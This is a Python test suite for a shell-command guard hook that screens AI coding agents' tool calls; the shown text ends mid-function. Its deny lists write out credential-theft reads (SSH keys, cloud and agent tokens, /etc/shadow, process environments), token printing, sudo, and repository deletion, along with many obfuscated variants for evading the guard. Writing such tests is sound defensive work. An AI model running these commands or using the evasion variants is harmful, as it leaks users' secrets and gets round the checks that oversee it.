#!/usr/bin/env python3
"""Tests for bash-guard.py. Run with plain python3, from any directory:

    python3 .claude/hooks/tests/test_bash_guard.py [path/to/another/bash-guard.py]

Every case feeds the hook a PreToolUse payload on stdin; no case runs the command
it describes. Repositories, worktrees and the home directory are temporary, so
the real checkout is never touched. In a case, @MAIN@, @TREE@, @OTHER@ and @HOME@
stand for the main checkout, a linked worktree, an unrelated repository and the
home directory; `acme` owns the `origin` remote and `evil` is somebody else.
"""
from __future__ import annotations

import importlib.util
import json
import os
import random
import subprocess
import sys
import tempfile
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

sys.dont_write_bytecode = True  # leave no __pycache__ in the checkout
GUARD = Path(sys.argv[1] if len(sys.argv) > 1 else
             Path(__file__).resolve().parents[1] / "bash-guard.py").resolve()

ANTIGRAVITY_TOOLS = ("run_command", "write_file")  # its hook input differs from Claude's

# (group, commands to deny, commands to allow). A case is a command, or a
# command with options: cwd, project, tool, env.
CASES = [
    ("sudo", [
        "sudo ls",
        "sudo",
        "/usr/bin/sudo -n ls",
        "'sudo' ls",
        "su\\\ndo ls",
        "true && sudo ls",
        "echo $(sudo ls)",
        "FOO=1 sudo ls",
        "env FOO=1 sudo ls",
        "timeout 5 sudo ls",
        "echo x | xargs sudo rm",
        "if true; then sudo ls; fi",
        "bash -c 'sudo ls'",
        "find . -name x -exec sudo rm {} \\;",
    ], [
        "pseudo-tool --flag x",
        "command -v sudo && echo yes",
        "git commit -m 'Remove sudo from the image'",
        "grep -rn 'sudo apt' .devcontainer",
        "cat <<'EOF' > notes.txt\nsudo apt install x\nEOF",
        "echo done # sudo ls",
    ]),

    ("gh: owner of the repository", [
        "gh repo view evil/repo",
        "gh pr list --repo evil/repo",
        "gh pr list --repo=evil/repo",
        "gh pr list -R evil/repo",
        "gh pr list -Revil/repo",
        "gh pr list -R=evil/repo",
        "gh pr list -R 'evil/repo'",
        "gh pr list '-R' \"evil\"/repo",
        "gh pr view 3 -wR evil/repo",
        "gh -R evil/repo issue list",
        "gh issue -R evil/repo list",
        "gh pr list -R github.com/evil/repo",
        "gh pr list -R https://github.com/evil/repo",
        "gh pr list -R ghe.example.com/acme/widget",
        "gh issue create --title 'a; b | c' -R evil/repo",
        "gh pr list \\\n  -R evil/repo",
        "\"gh\" pr list -R evil/repo",
        "/usr/local/bin/gh pr list -R evil/repo",
        "GH_REPO=evil/repo gh issue list",
        "export GH_REPO=evil/repo; gh issue list",
        "R=evil/repo; gh issue list -R $R",
        "for r in evil/a evil/b; do gh issue list -R \"$r\"; done",
        "for r in acme/a acme/b evil/c; do gh issue list -R \"$r\"; done",
        "for o in acme evil; do for r in a b c; do gh issue list -R $o/$r; done; done",
        "for a in acme ev; do for b in '' il; do gh issue list -R $a$b/x; done; done",
        "for r in " + "acme/a " * 300 + "evil/b; do gh issue list -R $r; done",
        ("gh issue list", {"env": {"GH_REPO": "evil/repo"}}),
        "GH_REPO=evil/repo gh repo sync --source acme/upstream",
        "GH_REPO=evil/repo gh pr view http-fix",
        "for r in " + "https://github.com/acme/a " * 300 + "https://github.com/evil/b; do git clone $r; done",
        ("gh api 'repos/{owner}/{repo}/issues'", {"env": {"GH_REPO": "evil/repo"}}),
        "echo $(gh pr list -R evil/repo)",
        "bash -c 'gh pr list -R evil/repo'",
        "bash <<'EOF'\ngh pr list -R evil/repo\nEOF",
        "echo 'gh pr list -R evil/repo' | sh",
        "eval gh pr list -R evil/repo",
        "gh search issues bug --repo acme/widget,evil/repo",
        "gh repo clone evil/repo",
        "gh repo clone https://github.com/evil/repo",
        "gh repo clone git@github.com:evil/repo.git",
        "gh repo edit evil/repo --description x",
        "gh repo sync evil/repo",
        "gh repo sync acme/widget --source evil/repo",
        "gh repo sync acme/widget -s evil/repo",
        "gh repo view --json name evil/repo",
        "gh repo unarchive evil/repo",
        "gh extension install evil/gh-tool",
        "gh pr view https://github.com/evil/repo/pull/3",
    ], [
        "gh pr list",
        "gh repo view",
        "gh repo view acme/widget --json name",
        "gh pr list -R acme/widget",
        "gh pr list -R ACME/other",
        "gh pr list -Racme/widget",
        "gh pr list -R github.com/acme/widget",
        "gh repo clone acme/widget /tmp/some/dir",
        "gh repo clone widget",
        "gh repo edit acme/widget --description 'evil/repo look-alike'",
        "gh repo edit acme/widget --homepage https://github.com/evil/repo",
        "gh repo sync acme/widget --source acme/upstream",
        "for r in acme/a acme/b; do gh issue list -R \"$r\"; done",
        ("gh issue list", {"env": {"GH_REPO": "acme/other"}}),
        ("GH_REPO=acme/other gh issue list", {"env": {"GH_REPO": "evil/repo"}}),
        ("gh issue list -R acme/widget", {"env": {"GH_REPO": "evil/repo"}}),
        ("gh repo view acme/widget", {"env": {"GH_REPO": "evil/repo"}}),
        ("gh api repos/acme/widget/issues", {"env": {"GH_REPO": "evil/repo"}}),
        "for i in " + "1 " * 300 + "; do gh issue view $i; git log -$i; git fetch origin; done",
        "for i in " + "1 2 3 4 5 6 7 8 9 " * 3 + "; do for j in " + "a b c " * 9 + "; do echo $i$j; done; done",
        ("gh auth status", {"env": {"GH_REPO": "evil/repo"}}),
        "gh issue list -R \"$(git config my.repo)\"",
        "gh pr view https://github.com/acme/widget/pull/3",
        "gh issue comment 5 --body https://github.com/evil/repo/issues/1",
        "gh issue create --title x --body 'see gh pr list -R evil/repo'",
        "gh issue list --search bug-Related/x",
        "gh pr list && grep -R evil/repo src",
        "gh pr merge 5 -s -d",
    ]),

    ("gh api: owner of the repository", [
        "gh api repos/evil/repo/issues",
        "gh api /repos/evil/repo",
        "gh api 'repos/evil/repo/issues?state=all'",
        "gh api --jq '.[].title' repos/evil/repo/issues",
        "gh api https://api.github.com/repos/evil/repo/issues",
        "gh api repos//evil/repo",
        "gh api repos/acme/../evil/repo",
        "gh api \\\nrepos/evil/repo/contents/",
        "gh api repos/$SOME_UNSET_OWNER/repo/issues",
        "gh api graphql -f query='{ repository(owner: \"evil\", name: \"repo\") { id } }'",
        "gh api graphql --input - <<'EOF'\n{\"query\": \"{ repository(owner: \\\"evil\\\", name: \\\"r\\\") { id } }\"}\nEOF",
        "gh api graphql --input - <<'EOF'\n{\"query\": \"query($o: String!) { repository(owner: $o, name: 1) { id } }\", "
        "\"variables\": {\"o\": \"evil\"}}\nEOF",
        "echo '{ repository(owner: \"evil\", name: \"r\") { id } }' | gh api graphql -F query=@-",
        "gh api graphql -F who=evil -f query='query($who: String!) { repository(owner: # account\n $who, name: \"r\") { id } }'",
        "gh api graphql -F owner=evil -F name=repo -f query='query($owner: String!, "
        "$name: String!) { repository(owner: $owner, name: $name) { id } }'",
    ], [
        "gh api user",
        "gh api rate_limit",
        "gh api repos/acme/widget",
        "gh api repos/{owner}/{repo}/issues",
        "gh api repos/:owner/:repo/milestones -f title=v1",
        "gh api \"repos/$(gh repo view --json nameWithOwner -q .nameWithOwner)/issues\"",
        "R=$(gh repo view --json nameWithOwner -q .nameWithOwner); gh api repos/$R/pulls",
        "gh api graphql -F owner='{owner}' -F name='{repo}' -f query='query($owner: String!, "
        "$name: String!) { repository(owner: $owner, name: $name) { id } }'",
    ]),

    ("gh repo: irreversible actions", [
        "gh repo delete acme/widget --yes",
        "gh repo delete",
        "gh repo create acme/new --private",
        "gh repo new acme/new",
        "gh repo fork acme/widget",
        "gh repo rename new-name",
        "gh repo archive acme/widget",
        "gh repo transfer acme/widget other",
        "gh \"repo\" 'delete' acme/widget",
        "gh repo \\\n delete acme/widget",
        "gh -R acme/widget repo rename x",
        "gh repo -R acme/widget rename x",
        "cd /tmp && gh repo delete acme/widget",
        "echo acme/widget | xargs gh repo delete",
        "f() { gh repo delete acme/widget; }; f",
        "x=$((1<<2))\ngh repo delete acme/widget",
        "((x = 1 << 2)); gh repo delete acme/widget",
        "echo \"$(gh repo delete acme/widget)\"",
        "echo `gh repo delete acme/widget`",
        "cat <<EOF\n$(gh repo delete acme/widget)\nEOF",
    ], [
        "gh repo list acme",
        "gh repo create --help",
        "gh repo edit --description 'how to delete a repo'",
        "git commit -m 'Block gh repo delete and gh repo create'",
        "git commit -m \"$(cat <<'EOF'\nBlock `gh repo delete` (and gh repo create)\n\n"
        "It's done; don't run gh repo fork.\nEOF\n)\"",
        "gh issue create --title x --body-file - <<'EOF'\nRun gh repo delete acme/widget\nEOF",
        "gh pr create --title 'gh repo delete' --body \"Blocks \\`gh repo delete\\`\"",
        "grep -rn 'gh repo delete' .",
        "rg \"gh repo (delete|create)\" README.md",
        "python3 - <<'EOF'\nprint('gh repo delete acme/widget')\nEOF",
    ]),

    ("gh api: creating, deleting, renaming, archiving a repository", [
        "gh api -X DELETE repos/acme/widget",
        "gh api repos/acme/widget -X DELETE",
        "gh api -XDELETE repos/acme/widget",
        "gh api -X=DELETE repos/acme/widget",
        "gh api --method DELETE repos/acme/widget",
        "gh api repos/acme/widget --method=delete",
        "gh api -iX DELETE /repos/acme/widget/",
        "gh api -X 'DELETE' \"repos/acme/widget\"",
        "gh api -X DELETE \\\n  repos/acme/widget",
        "gh api -X DELETE repos/{owner}/{repo}",
        "gh api -X DELETE repos/acme/x/../widget",
        "gh api -X DELETE https://api.github.com/repos/acme/widget",
        "gh api -X DELETE repositories/12345",
        "gh -X DELETE api repos/acme/widget",
        "M=DELETE; gh api -X $M repos/acme/widget",
        "gh api -X DELETE \"repos/$(gh repo view --json nameWithOwner -q .nameWithOwner)\"",
        "gh api user/repos -f name=new",
        "gh api --method POST /user/repos --input body.json",
        "gh api orgs/acme/repos -f name=new",
        "gh api repos/acme/template/generate -f owner=acme -f name=new",
        "gh api -X POST repos/acme/widget/forks",
        "gh api repos/acme/widget/transfer -f new_owner=other",
        "gh api -X PATCH repos/acme/widget -f name=renamed",
        "gh api -fname=renamed --method PATCH repos/acme/widget",
        "gh api -X PATCH repos/acme/widget -F archived=true",
        "gh api -X PATCH repos/acme/widget --input body.json",
        "gh api graphql -f query='mutation { createRepository(input: {name: \"x\"}) { clientMutationId } }'",
        "gh api graphql -f query='mutation { archiveRepository(input: {repositoryId: \"x\"}) { clientMutationId } }'",
        "gh api graphql -f query='mutation { updateRepository(input: {repositoryId: \"x\", name: \"y\"}) { clientMutationId } }'",
        "gh api graphql --input - <<'EOF'\n{\"query\": \"mutation { createRepository(input: {name: 1}) { id } }\"}\nEOF",
    ], [
        "gh api user/repos",
        "gh api orgs/acme/repos --paginate",
        "gh api repos/acme/widget/forks",
        "gh api -X GET repos/acme/widget/issues -f state=all",
        "gh api repos/acme/widget/issues -f title='delete the repo' -f body='name=x'",
        "gh api repos/acme/widget/issues/5/comments -f body='gh api -X DELETE repos/acme/widget'",
        "gh api -X PATCH repos/acme/widget/issues/5 -f state=closed",
        "gh api -X PATCH repos/acme/widget/milestones/2 -f state=closed",
        "gh api -X DELETE repos/acme/widget/issues/comments/9",
        "gh api -X DELETE repos/acme/widget/git/refs/heads/old",
        "gh api repos/acme/widget/labels -f name=bug",
        "R=$(gh repo view --json nameWithOwner -q .nameWithOwner); gh api repos/$R/labels -f name=bug",
        "gh api -X PUT repos/acme/widget/pulls/3/merge",
        "gh api repos/acme/widget/pulls -f title=x -f head=b -f base=main",
        "gh api -X PATCH repos/acme/widget -f description='new name=x'",
        "gh api -X PATCH repos/acme/widget -F archived=false",
        "gh api graphql -f query='mutation { addComment(input: {subjectId: \"x\", "
        "body: \"createRepository(input)\"}) { clientMutationId } }'",
        "gh api graphql -f query='query { viewer { login } }'",
        "gh api graphql --input - <<'EOF'\n{\"query\": \"{ repository(owner: \\\"acme\\\", name: \\\"r\\\") { id } }\"}\nEOF",
        "gh api graphql --input - <<'EOF'\n[1, 2]\nEOF",
        "git commit -m 'Block gh api -X DELETE repos/acme/widget'",
    ]),

    ("GitHub token", [
        "gh auth token",
        "gh auth token --hostname github.com",
        "gh 'auth' \"token\"",
        "gh auth \\\ntoken",
        "export GH_TOKEN=$(gh auth token)",
        "curl -H \"Authorization: Bearer $(gh auth token)\" https://api.github.com/user",
        "gh auth status --show-token",
        "gh auth status -t",
    ], [
        "gh auth status",
        "gh auth status --hostname github.com",
        "git commit -m 'Block gh auth token'",
        "grep -rn 'gh auth token' .",
        "cat <<'EOF' >> notes.md\ngh auth token is blocked\nEOF",
    ]),

    ("git: owner in a URL", [
        "git clone https://github.com/evil/repo",
        "git clone 'https://github.com/evil/repo.git' dir",
        "git clone git@github.com:evil/repo.git",
        "git clone github.com:evil/repo.git",
        "git clone ssh://git@ssh.github.com:443/evil/repo",
        "git clone https://token@github.com/evil/repo",
        "git clone https://www.github.com/evil/repo",
        "git fetch https://github.com/evil/repo main",
        "git pull \\\n https://github.com/evil/repo",
        "git push git@github.com:evil/repo main",
        "git ls-remote https://github.com/evil/repo",
        "git submodule add https://github.com/evil/repo vendor/repo",
        "git remote add up https://github.com/evil/repo",
        "git -C /tmp remote set-url origin https://github.com/evil/repo",
        "git config remote.origin.url https://github.com/evil/repo",
        "git -c protocol.version=2 clone https://github.com/evil/repo",
        "git -c remote.origin.url=https://github.com/evil/repo fetch origin",
        "git -c url.https://github.com/evil/repo.insteadOf=x pull",
    ], [
        "git clone https://github.com/acme/other",
        "git clone git@github.com:Acme/other.git",
        "git clone https://gitlab.com/evil/repo",
        "git clone ../local/repo",
        "git fetch origin main",
        "git push -u origin feature/x",
        "git remote -v",
        "git remote add up https://github.com/acme/upstream",
        "git config --global url.https://github.com/.insteadOf git@github.com:",
        "git commit -m 'Port https://github.com/evil/repo/pull/1'",
        "git log --grep https://github.com/evil/repo/issues/1",
    ]),

    ("allowed owners without a github.com origin", [
        ("gh repo view acme/widget", {"project": "@OTHER@"}),
        ("gh repo view tmp/repo", {"project": "@OTHER@"}),
        ("gh api repos/acme/widget", {"project": "@OTHER@"}),
        ("git clone https://github.com/acme/widget", {"project": "@OTHER@"}),
        ("gh repo view evil/repo", {"project": "@OTHER@", "env": {"BASH_GUARD_ALLOWED_OWNERS": "acme"}}),
        ("gh repo view evil/repo", {"project": "@LOOKALIKE@"}),
        ("gh repo view acme/widget", {"project": "@HOME@"}),
    ], [
        ("gh pr list", {"project": "@OTHER@"}),
        ("gh api repos/{owner}/{repo}/issues", {"project": "@OTHER@"}),
        ("git push origin main", {"project": "@OTHER@"}),
        ("gh repo view acme/widget", {"project": "@OTHER@", "env": {"BASH_GUARD_ALLOWED_OWNERS": "x, Acme"}}),
        ("gh repo view friend/repo", {"env": {"BASH_GUARD_ALLOWED_OWNERS": "friend"}}),
        ("gh repo view acme/widget", {"env": {"BASH_GUARD_ALLOWED_OWNERS": "friend"}}),
        ("gh repo view acme/widget", {"project": None}),
        ("gh repo view acme/widget", {"project": None, "cwd": "@TREE@"}),
    ]),

    ("credential files", [
        "cat ~/.ssh/id_rsa",
        "cat $HOME/.ssh/id_rsa",
        "cat \"${HOME}/.ssh/id_rsa\"",
        "cat @HOME@/.ssh/id_rsa",
        "cat '@HOME@/.aws/credentials'",
        "cat /@HOME@//.ssh///id_rsa",
        "cat ~/work/../.ssh/id_rsa",
        "cat ~/.ssh/./id_rsa",
        "cat ~/.config/gh/hosts.yml",
        "cat ~/.netrc",
        "cat /etc/shadow",
        "cat ~/.claude/.credentials.json",
        "cat ~/.claude/.claude.json",
        "cat ~/.claude/projects/../.credentials.json",
        "cat ~/.claude/.cred*",
        "cat ~/.codex/auth.json",
        "jq .tokens ~/.codex/auth.json",
        "c\\\nat ~/.codex/auth.json",
        "'cat' ~/.codex/auth.json",
        "cp ~/.codex/auth.json /tmp/x",
        "base64 < ~/.codex/auth.json",
        "while read -r l; do echo \"$l\"; done < ~/.codex/auth.json",
        "F=~/.codex/auth.json; cat $F",
        "cd ~/.codex && cat auth.json",
        "cd ~/.ssh && cat id_rsa",
        "for f in ~/.ssh/id_rsa; do cat $f; done",
        "echo ~/.ssh/id_rsa | xargs cat",
        "echo \"$(cat ~/.codex/auth.json)\"",
        "bash -c 'cat ~/.codex/auth.json'",
        "grep x --file=$HOME/.ssh/id_rsa",
        "sed -n 1,3p ~/.ssh/id_rsa",
        "awk '{print}' ~/.aws/credentials",
        "ls ~/.ssh",
        "tar czf /tmp/x.tgz ~/.claude",
        "cp -r ~/.codex /tmp/x",
        "grep -rn token ~/.claude",
        "rg token ~/.codex",
        "find ~/.claude -name '*.json' -exec cat {} +",
        "python3 -c \"print(open('@HOME@/.ssh/id_rsa').read())\"",
        "python3 - <<'PY'\nimport os\nopen(os.path.expanduser('~/.codex/auth.json'))\nPY",
        "node -e \"require('fs').readFileSync('@HOME@/.aws/credentials')\"",
        "echo \"open('@HOME@/.ssh/id_rsa')\" | python3",
        "perl x.pl ~/.aws/credentials",
        ("cat /srv/codex/auth.json", {"env": {"CODEX_HOME": "/srv/codex"}}),
        ("cat .codex/auth.json", {"cwd": "@HOME@"}),
        "cat ~/.gemini/api-key",
        "cat ~/.gemini/antigravity-cli/antigravity-oauth-token",
        "grep -rn key ~/.gemini",
        "git blame --contents ~/.gemini/api-key README.md",
        "cat /proc/self/environ",
        "tr '\\0' '\\n' < /proc/1/environ",
        # Folders above a credential
        "rg token ~",
        "rg token ~/.config",
        "rg token ~/.conf*",
        "rg token -g '*.yml' ~/.config",
        "grep -rn token /",
        "grep -rn token ~/..",
        "grep -r --include='*.json' token $HOME",
        "cp -r ~/.config /tmp/x",
        "cp -rt /tmp/x ~/.config",
        "tar czf /tmp/x.tgz ~",
        "rsync -a ~/ /tmp/x",
        "find ~ -name '*.json' -exec cat {} +",
        "diff -r /tmp/x ~/.config",
        "git diff --no-index /tmp/x ~/.config",
        "git diff /tmp/x ~/.config",
        "git grep --no-index token ~/.config",
        ("grep -rn token /srv", {"env": {"CODEX_HOME": "/srv/codex"}}),
        ("grep -rn token /sr*", {"env": {"CODEX_HOME": "/srv/codex"}}),
        # The current folder, named or not
        "cd ~ && rg token",
        "cd ~ && rg -g '*.json' token",
        "cd ~ && rg token .",
        "cd ~/.ssh && grep -r x",
        ("grep -rn token", {"cwd": "@HOME@/.config"}),
        # Other ways to the same files
        "wc --files0-from=$HOME/.gemini/api-key",
        "grep -ra GEMINI /proc/self/",
        "rg -a GEMINI /proc",
        "cat /proc/self/root/@HOME@/.gemini/api-key",
        "cat /proc/self/cwd/x",
        "mv docs ~/.claude",
        "rg token ~/{.config,work}",
        ("cat /srv/codex/{auth.json,config.toml}", {"env": {"CODEX_HOME": "/srv/codex"}}),
        ("cat /srv/codex/[^b]uth.json", {"env": {"CODEX_HOME": "/srv/codex"}}),
        ("rg -f/srv/codex/auth.json .", {"env": {"CODEX_HOME": "/srv/codex"}}),
        ("git -C /srv/codex/x diff --no-index /dev/null ../auth.json", {"env": {"CODEX_HOME": "/srv/codex"}}),
        "grep -d recurse token ~",
        "grep -5r token ~",
        "tar czf /tmp/x.tgz -C ~ .",
        ("git grep --no-index token", {"cwd": "@HOME@"}),
        ("rg --color never token", {"cwd": "@HOME@"}),
        ("rg --sortr path --threads 2 token", {"cwd": "@HOME@"}),
        ("grep -rn --binary-files text token", {"cwd": "@HOME@"}),
        ("ls | grep -r token", {"cwd": "@HOME@"}),
        ("grep -5e. /srv/codex/auth.json", {"env": {"CODEX_HOME": "/srv/codex"}}),
        ("git blame -S../srv/codex/auth.json a", {"cwd": "/tmp", "env": {"CODEX_HOME": "/srv/codex"}}),
        "grep -r token /proc/[0-9]*",
        "grep -r token /proc/self/task",
        "tar -czf /tmp/x.tgz -C$HOME .",
        "tar -czf /tmp/x.tgz --directory=$HOME .",
        ("find -type f -exec cat {} +", {"cwd": "@HOME@"}),
        "cd ~ && find -L -type f -exec cat {} +",
        "find ~ -type f -exec test -s {} \\; -exec cat {} +",
        ("fd -t f -x cat", {"cwd": "@HOME@"}),
        "fd -e json . ~ -x cat",
        "fd --hidden --search-path ~ -x cat",
        "fd --search-path=$HOME/.config -x cat",
        "find -O3 ~ -type f -exec cat {} +",
        "find -L -- ~ -type f -exec cat {} +",
        "find ~ -type f -print0 | xargs -0 cat",
        "find ~/.config | grep json | xargs grep token",
        "cd ~ && find -type f | xargs cat",
        "find ~ -type f -print0 | /usr/bin/xargs -0 cat",
        "cd ~ && fd --hidden -t f json -x cat",
        "cd ~ && fd --hidden --max-depth 3 --type f json -x cat",
        "cd ~ && fd -x cat",
    ], [
        "rg -e / src",
        "rg -t sh $HOME .devcontainer",
        "rg -A 3 /etc src",
        "grep -rn --include '*.sh' /etc .",
        "git grep -n /etc",
        "git grep 'path=/'",
        "find . -name '*.py' -exec grep -l / {} +",
        "find / -name libfoo.so -exec ls -l {} +",
        "curl -fsSL https://example.com/x.tgz | tar xz -C ~",
        "tar czf y.tgz -C ~ work",
        "rsync -avt docs ~/",
        "rsync -a docs ~/ --delete",
        "rsync -a --include='/src/***' --exclude='/*' a/ b/",
        "cp -r docs ~ -v",
        ("rg --version", {"cwd": "@HOME@"}),
        ("rg --type-list", {"cwd": "@HOME@"}),
        ("cat x.bin | grep -a token", {"cwd": "@HOME@"}),
        "rg --color never /etc src",
        "rg MemTotal /proc/meminfo",
        "rg Threads /proc/self/status",
        "find . -type f -exec test -s {} \\; -exec cat {} +",
        "find -name '*.py' -exec cat {} +",
        "find ~ -type f -exec test -s {} \\; -exec ls {} +",
        "fd -e py -x wc -l",
        ("fd -e py . work -x wc -l", {"cwd": "@HOME@/work"}),
        ("fd --hidden -t f json work -x cat", {"cwd": "@HOME@"}),
        "find ~ -name '*.log' | xargs ls -l",
        "find ~ -name '*.log' | xargs",
        "find . -name '*.py' | xargs grep -n token",
        "find ~/work -name '*.py' -print0 | xargs -0 cat",
        "tar -czf /tmp/x.tgz -C$HOME work",
        "curl -d '[" + '{"a": 1, "b": 2}, ' * 3000 + "]' https://example.com",
        ("rg token work/*", {"cwd": "@HOME@"}),
        "rg token",
        "rg token docs",
        "rg / .claude",
        "grep -rn token ~/work",
        "rg token ~/.config/other",
        "cd ~ && ls | rg token",
        "cd ~ && rg token @MAIN@/.claude",
        "cd ~ && grep token notes.txt",
        "cp -r docs ~",
        "mv notes.txt ~/",
        "rsync -a docs ~/",
        "cp notes.txt ~/.config",
        "ls ~ ~/.config",
        "find ~ -name '*.json'",
        "git diff main",
        "git diff --no-index docs/a docs/b",
        "git grep token",
        "git -C @MAIN@ diff",
        "diff -r docs/a docs/b",
        "wc -l README.md",
        "cat /proc/cpuinfo",
        "cat ~/.gemini/antigravity-cli/settings.json",
        "git blame README.md",
        "cat /proc/self/status",
        "git diff --output=x.patch main",
        "rg --pre ./to-text.sh needle docs",
        "cat README.md",
        "cat ~/notes.txt",
        "ls -la ~/.claude",
        "cat ~/.claude/settings.json",
        "cat ~/.claude/projects/p/memory/MEMORY.md",
        "sed -n 1,50p ~/.claude/projects/p/tool-results/out.txt",
        "head -c 2000 @HOME@/.claude/projects/p/s/tool-results/out.txt",
        "grep -rn needle ~/.claude/projects",
        "cat ~/.codex/config.toml",
        "ls ~/.codex/*.toml",
        "wc -l ~/.claude/*.json | sort",
        "cat ~/.ssh-notes",
        "cat docs/.ssh/example",
        "test -f ~/.codex/auth.json && codex exec 'x' | head",
        "[ -f ~/.codex/auth.json ] || cat README.md",
        "git commit -m 'Deny ~/.codex/auth.json and find more paths'",
        "git commit -m \"Block more reads of $HOME/.codex/auth.json\" && git log | head -1",
        "grep -rn '~/.codex/auth.json' README.md",
        "grep -n /home/x/.claude/.credentials.json README.md",
        "grep -n @HOME@/.codex/auth.json README.md",
        "cat >> notes.md <<'EOF'\nDeny ~/.codex/auth.json and find ~/.claude/.credentials.json\nEOF",
        "gh pr create --title x --body \"$(cat <<'EOF'\n- `~/.codex/auth.json` can't be read\nEOF\n)\"",
        "python3 setup.py README.md",
    ]),

    ("worktree discipline", [
        "git checkout -b x/y",
        "git checkout feature",
        "git checkout 'feature'",
        "git checkout -",
        "git checkout -qb x",
        "git checkout --detach",
        "git checkout --orphan x",
        "git checkout --orphan=x",
        "git checkout --track origin/x",
        "git switch feature",
        "git switch some-remote-branch",
        "git switch -c x",
        "git switch --create=x",
        "git switch --force-create x",
        "git switch -d HEAD",
        "git switch -",
        "git -c core.pager=cat checkout -b x",
        "git status\ngit checkout -b x",
        "cd .claude\ngit checkout -b x",
        "git checkout -b x && cd @TREE@",
        "(cd @TREE@ && git status); git status; git checkout -b x",
        "bash -c 'git checkout -b x'",
        ("git checkout -b x", {"cwd": "@MAIN@/.claude"}),
        ("git -C @MAIN@ checkout -b x", {"cwd": "@TREE@"}),
        ("cd @MAIN@ && git switch feature", {"cwd": "@TREE@", "project": "@TREE@"}),
    ], [
        "git checkout main",
        "git switch main",
        "git checkout -- README.md",
        "git checkout feature -- README.md",
        "git checkout README.md",
        "git checkout .",
        "git status",
        "git worktree add .worktrees/x/y -b x/y main",
        "cd @TREE@ && git checkout -b x",
        "cd \"@TREE@\" && git checkout -b x",
        "git -C @TREE@ checkout -b x",
        "git -C @TREE@ -c core.pager=cat switch -c x",
        "git worktree add .worktrees/x/y && cd .worktrees/x/y && git checkout -b x",
        ("git checkout -b x", {"cwd": "@TREE@"}),
        ("git checkout -b x", {"cwd": "@TREE@", "project": "@TREE@"}),
        ("git checkout -b x", {"cwd": "@OTHER@"}),
        "git commit -m 'git checkout feature is blocked'",
        "cat <<'EOF' > notes.txt\ngit checkout feature\nEOF",
        "grep -rn 'git switch -c' README.md",
    ]),

    ("tools", [
        ("gh auth token", {"tool": "Monitor"}),
        ("while true; do gh repo delete acme/widget; sleep 5; done", {"tool": "Monitor"}),
    ], [
        ("tail -f build.log", {"tool": "Monitor"}),
        ("gh auth token", {"tool": "Write"}),
        ("", {}),
        ("echo 'unterminated", {}),
        ("cat <<EOF\nno end marker", {}),
        ("cat > big.txt <<'EOF'\n" + "it's `text` (gh repo delete) $x\n" * 10000 + "EOF", {}),
    ]),

    ("following cd, and arguments after --", [
        "pushd @TREE@; popd; git switch -c x",
        "cd @TREE@; cd -; git switch -c x",
        "grep -- -x ~/.ssh/id_rsa",
    ], [
        "pushd @TREE@; git switch -c x; popd",
        "cd @TREE@; pushd /tmp; popd; git switch -c x",
        "grep -- '-~/.ssh' README.md",
    ]),

    ("token output", [
        ('echo $GH_TOKEN', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ('echo "token: ${GH_TOKEN}"', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ('printf %s "$GH_TOKEN"', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ('printenv GH_TOKEN', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ('bash -c "echo $GH_TOKEN"', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ('echo x | cat; echo $GH_TOKEN', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ('echo $GH_TOKEN | cat', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ('printenv GH_TOKEN | tee /dev/null', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ('echo $GH_TOKEN | cat | gh auth login --with-token', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
    ], [
        ('echo "$GH_TOKEN" | gh auth login --with-token', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ('echo ${GH_TOKEN:+set}', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ('[ -n "$GH_TOKEN" ] && echo set', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ('printenv PATH', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ('echo $GH_TOKEN | wc -c', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ("echo '$GH_TOKEN'", {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        ('curl -H "Authorization: Bearer $GH_TOKEN" https://api.github.com/user', {"env": {"GH_TOKEN": "s3cr3t-value-0123456789"}}),
        "echo $GH_TOKEN",
    ]),

    ("calls from Antigravity", [
        ("sudo ls", {"tool": "run_command"}),
        ("cat ~/.ssh/id_rsa", {"tool": "run_command"}),
        ("git diff --no-index /dev/null ~/.gemini/api-key", {"tool": "run_command"}),
        ("rg token ~/.config", {"tool": "run_command"}),
        ("git diff docs ~/.config", {"tool": "run_command"}),
        ("wc --files0-from=@HOME@/.gemini/api-key", {"tool": "run_command"}),
        ("gh repo delete acme/widget", {"tool": "run_command", "project": None}),
        ("gh pr list -R evil/repo", {"tool": "run_command", "project": None}),
        ("git checkout -b x", {"tool": "run_command", "project": None}),
        ("git diff --output=README.md", {"tool": "run_command"}),
        ("git log --output README.md", {"tool": "run_command"}),
        ("rg --pre ./x.sh foo", {"tool": "run_command"}),
        ("rg --pre=./x.sh foo", {"tool": "run_command"}),
        ("printenv GEMINI_API_KEY", {"tool": "run_command", "env": {"GEMINI_API_KEY": "s3cr3t-value-0123456789"}}),
        ("echo $GEMINI_API_KEY", {"tool": "run_command", "env": {"GEMINI_API_KEY": "s3cr3t-value-0123456789"}}),
    ], [
        ("git diff main", {"tool": "run_command", "project": None}),
        ("git diff --output-indicator-new=x main", {"tool": "run_command"}),
        ("rg --pre-glob '*.pdf' foo", {"tool": "run_command"}),
        ("gh pr list -R acme/widget", {"tool": "run_command", "project": None}),
        ("git checkout -b x", {"tool": "run_command", "project": None, "cwd": "@TREE@"}),
        ("sudo ls", {"tool": "write_file"}),
    ]),
]


def git(*args: str) -> None:
    subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.com",
                    "-c", "init.defaultBranch=main", *args], check=True, capture_output=True)


def make_fixtures(root: Path) -> dict:
    main, tree = root / "main", root / "main/.worktrees/demo/slug"
    other, lookalike, home = root / "other", root / "lookalike", root / "home"
    home.mkdir()
    # `other` has a local path as origin; `lookalike` only resembles github.com.
    for path, origin in ((main, "git@github.com:Acme/widget.git"), (other, "/tmp/repo"),
